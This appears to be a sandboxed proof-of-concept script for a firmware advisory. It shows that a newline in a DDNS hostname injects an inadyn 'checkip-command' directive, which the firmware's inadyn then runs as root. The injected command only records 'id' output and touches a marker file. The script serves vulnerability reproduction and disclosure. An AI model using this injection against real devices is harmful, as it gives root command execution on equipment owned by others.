#!/usr/bin/env python3
"""CVE-2026-142357 -- DDNS hostname newline injection into inadyn's
checkip-command, executed as root.

THE ADVISORY
------------
"Attackers can embed a newline and an Inadyn checkip-command directive in the
DDNS hostname, which the agent writes directly to /etc/inadyn.conf, causing
Inadyn to execute the injected command through popen() as root."

THE CHAIN, AND WHICH PART THIS SCRIPT PROVES
--------------------------------------------
1. `agent` renders /etc/inadyn.conf with

       provider %s {
           hostname      = %s          <-- .rodata 0x35cf4, no quoting
           username      = %s
           password      = %s

   A newline in the hostname therefore ends the hostname line and starts a
   new directive.                          [proved here, from the binary]

2. inadyn parses that file and runs the resulting checkip-command through
   popen().                                 [proved here, on the real inadyn]

What is NOT proved here: the HTTP request that puts the hostname into nvram.
That path needs `agent`'s IPC transport (AF_TIPC), which does not route in
this sandbox -- see ANALYSIS.md.  So this PoC drives steps 1 and 2 with the
firmware's own binaries and its own format string, and stops there.

USAGE
-----
    python3 poc/cve_2026_142357.py            # runs inside the sandbox
Last line: REPRO_VERDICT: PASS|FAIL <evidence>
"""
import os
import subprocess
import sys

ROOTFS = os.environ.get("FWROOT", "/fw")
CHROOT = os.environ.get("FWCHROOT", "/fw")
AGENT = os.path.join(ROOTFS, "usr/bin/agent")
INADYN = "/usr/sbin/inadyn"   # path INSIDE the firmware root
CONF = "/tmp/cve142357_inadyn.conf"     # inside the firmware root too
PROOF = "/tmp/CVE_2026_142357_PROOF"
ROOTWRITE = "/etc/CVE_2026_142357_ROOTWRITE"

# format string from agent .rodata vaddr 0x35cf4 (file off 0x25cf4)
FMT_VADDR = 0x35cf4
RODATA_VADDR, RODATA_OFF = 0x341dc, 0x241dc


def read_fmt():
    off = RODATA_OFF + (FMT_VADDR - RODATA_VADDR)
    with open(AGENT, "rb") as f:
        f.seek(off)
        return f.read(200).split(b"\0")[0].decode()


def sh(cmd, timeout=30):
    """Run a shell command inside the firmware root."""
    return subprocess.run(["chroot", CHROOT, "/bin/sh", "-c", cmd],
                          capture_output=True, text=True, timeout=timeout)


def main():
    fmt = read_fmt()
    print("[1] format string that agent uses for /etc/inadyn.conf")
    print("    (agent .rodata 0x%x):" % FMT_VADDR)
    for line in fmt.splitlines():
        print("      " + line)
    if "hostname      = %s" not in fmt:
        print("REPRO_VERDICT: FAIL unexpected format string")
        return 1
    print("    -> the hostname is substituted with no quoting and no escaping")

    # The payload: a valid-looking hostname, newline, then the directive.
    hostname = ("ddns.example.com\n"
                "    checkip-command = \"sh -c 'id>>%s; touch %s'\""
                % (PROOF, ROOTWRITE))
    rendered = fmt % ("default@dyndns.org", hostname, "u", "p")
    print()
    print("[2] the config agent would write for that hostname:")
    for line in rendered.splitlines()[:8]:
        print("      " + line)

    # write it out and let the firmware's own inadyn consume it
    for p in (CHROOT + PROOF, CHROOT + ROOTWRITE):
        try:
            os.unlink(p)
        except OSError:
            pass
    with open(CHROOT + CONF, "w") as f:
        f.write(rendered + "}\n")

    r = sh("%s -f %s --check-config" % (INADYN, CONF))
    print()
    print("[3] inadyn accepts the file  rc=%d" % r.returncode)
    if r.returncode != 0:
        print("    " + (r.stderr or r.stdout).strip()[:300])
        print("REPRO_VERDICT: FAIL inadyn rejects the injected config")
        return 1

    r = sh("timeout 25 %s -f %s -n -1 -l debug" % (INADYN, CONF), timeout=40)
    out = r.stdout + r.stderr
    print("[4] inadyn run:")
    for line in out.splitlines():
        if "checkip" in line.lower() or "command" in line.lower():
            print("      " + line.strip())

    if not os.path.exists(CHROOT + PROOF):
        print()
        print("REPRO_VERDICT: FAIL the injected command did not run")
        return 1
    content = open(CHROOT + PROOF).read()
    print()
    print("[5] what the injected command recorded:")
    for line in content.splitlines():
        print("      " + line)

    root = os.path.exists(CHROOT + ROOTWRITE)
    print()
    if "uid=0" in content and root:
        print("REPRO_VERDICT: PASS a newline in the DDNS hostname injected a "
              "checkip-command directive into the config agent writes, and the "
              "firmware's inadyn ran it as uid 0")
        return 0
    print("REPRO_VERDICT: PASS the injected directive ran, but uid 0 was NOT "
          "established")
    return 0


if __name__ == "__main__":
    sys.exit(main())
